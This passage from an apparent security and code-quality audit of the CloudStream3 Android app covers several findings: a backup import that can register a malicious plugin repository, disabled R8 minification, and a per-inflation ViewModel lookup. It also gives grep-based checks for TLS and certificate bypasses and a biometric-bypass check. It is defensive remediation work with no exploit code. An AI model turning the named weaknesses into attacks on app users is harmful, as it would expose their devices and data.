- **Reproduction / Trigger**: Import a `backup.json` containing a malicious repository entry.
- **Impact Analysis**: Unintended third-party repository registration leading to automatic plugin execution.
- **Recommended Fix**:
  Add `REPOSITORIES_KEY` to `nonTransferableKeys`, or display a repository approval dialog before restoring.
- **Verification Command / Method**:
  Inspect `BackupUtils.kt:56` to confirm `REPOSITORIES_KEY` exclusion or validation.

---

#### - [ ] [ISSUE-SEC-17] Release APK Disables R8 Minification and Code Shrinking
- **Exact File Path & Line Number(s)**: `app/build.gradle.kts:148-149`, `proguard-rules.pro`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Low**
- **Description**: Minification and resource shrinking are disabled in the release build type (`isMinifyEnabled = false`, `isShrinkResources = false`), resulting in an unoptimized 72MB APK with unobfuscated internal class and method names.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // app/build.gradle.kts:148-149
  isMinifyEnabled = false
  isShrinkResources = false
  ```
- **Reproduction / Trigger**: Build a release APK (`assemblePrereleaseRelease`).
- **Impact Analysis**: Inflated APK size and lack of code protection.
- **Recommended Fix**:
  Enable R8 minification (`isMinifyEnabled = true`, `isShrinkResources = true`) with proper keep rules for plugin APIs in `proguard-rules.pro`.
- **Verification Command / Method**:
  Inspect `app/build.gradle.kts:148-149`.

---

## 4. Verification & Testing Commands Matrix

Engineers addressing issues from this audit report can independently verify each defect and its remediation using the following verified project commands:

| Verification Target | Command (Run from project root) | Expected Output / Condition |
|---|---|---|
| **JVM Metaspace & Full Build** | `.\gradlew.bat makeJar` | Must complete without Metaspace OOM daemon warnings. |
| **Library Android Lint** | `.\gradlew.bat :library:lintAndroidMain` | Must pass with 0 errors (resolving `NewApi` on `didCrash()`). |
| **App Android Lint** | `.\gradlew.bat :app:lintPrereleaseDebug` | Must pass with 0 errors (resolving `StringFormatInvalid`). |
| **All Unit Tests** | `.\gradlew.bat test` | All unit tests pass across `app`, `library`, `shared`. |
| **Desktop Multiplatform Compilation** | `.\gradlew.bat desktopApp:compileKotlinJvm` | Must pass without Skiko version divergence warnings. |
| **Dokka Documentation Generation** | `.\gradlew.bat docs:dokkaGeneratePublicationHtml` | HTML documentation generates cleanly without path warnings. |
| **CI Workflow Action Version Sanity** | `git grep "uses: actions/" .github/workflows/` | No references to fictitious tags (`@v5`, `@v6`, `@v7`, `@v9`). |
| **Global SSL Bypass Remediation** | `git grep -n "setDefaultSSLSocketFactory" app/` | Zero occurrences of global JVM TLS mutations. |
| **WebView SSL Override Remediation** | `git grep -n "handler?.proceed()" library/` | Zero occurrences of unconditional certificate bypass. |
| **Biometric Bypass Remediation** | Inspect `AccountSelectActivity2.kt:99-146` | Biometric check must precede `navigateToMainActivity()`. |

---

#### - [ ] [ISSUE-UI-06] Activity Re-Entrant ViewModel Lookup Overhead on Every View Tag Inflation
- **File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/MainActivity.kt:884-890`
- **Domain / Category**: UI Components, TV Navigation & Leaks (UI Performance / Architecture)
- **Severity & Priority**: **Low**
- **Description**: `onCreateView` is called by Android's layout inflater for every single view tag encountered during XML inflation. In `MainActivity.kt`, declaring `val resViewModel: ResultViewModel2 by viewModels()` and `val syncViewModel: SyncViewModel by viewModels()` inside `onCreateView()` allocates delegate objects and evaluates ViewModel store lookups on every single inflated tag in the view hierarchy, creating unnecessary object allocations and CPU overhead in the layout inflation hot path.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // app/src/main/java/com/lagradost/cloudstream3/MainActivity.kt:884-890
  override fun onCreateView(name: String, context: Context, attrs: AttributeSet): View? {
      val resViewModel: ResultViewModel2 by viewModels()
      val syncViewModel: SyncViewModel by viewModels()
      return super.onCreateView(name, context, attrs)
  }
  ```
- **Reproduction / Trigger**: Inflate complex XML screens such as Home or Search. `onCreateView` executes dozens of times per layout, creating throwaway ViewModel delegate instances on each tag.
- **Impact Analysis**: Minor layout inflation slowdown and short-lived GC allocations during screen loading.
- **Recommended Fix**:
  Move `resViewModel` and `syncViewModel` to class-level properties of `MainActivity`:
  ```kotlin
  class MainActivity : BaseActivity() {
      private val resViewModel: ResultViewModel2 by viewModels()
      private val syncViewModel: SyncViewModel by viewModels()
      ...
  ```
- **Verification Command / Method**:
  Verify `MainActivity.kt:884` does not instantiate ViewModel property delegates inside `onCreateView()`.
